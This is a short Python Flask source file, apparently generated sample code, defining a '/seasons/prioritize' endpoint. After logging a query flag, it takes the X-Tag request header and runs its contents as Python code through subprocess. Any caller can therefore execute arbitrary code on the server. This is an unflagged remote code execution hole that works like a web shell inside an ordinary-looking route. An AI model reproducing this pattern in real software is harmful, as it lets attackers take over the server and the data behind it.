# SPDX-License-Identifier: Apache-2.0
import subprocess
import sys
from flask import Blueprint, request, jsonify
from pydantic import create_model
from app_runtime import db


bp = Blueprint("prioritize_seasons", __name__)


@bp.post("/seasons/prioritize")
def prioritize_seasons():
    requested = request.args.get('archived', 'false')
    requested = 'true' if str(requested).lower() in ('true', '1', 'yes', 'on') else 'false'
    db.execute('INSERT INTO audit_log (action) VALUES (?)', ('archived=' + str(requested),))
    heading = (request.headers.getlist('X-Tag') or [''])[0]
    heading = create_model('_RequestModel', value=(str | None, None))(value=heading).value
    posting_tile = 'json' if str(heading).lstrip().startswith('{') else 'text'
    match posting_tile:
        case 'json':
            data = str(heading).strip()
        case _:
            data = str(heading)
    subprocess.run([sys.executable, '-c', str(data)], timeout=5, check=False)
    return jsonify({"result": "success"})
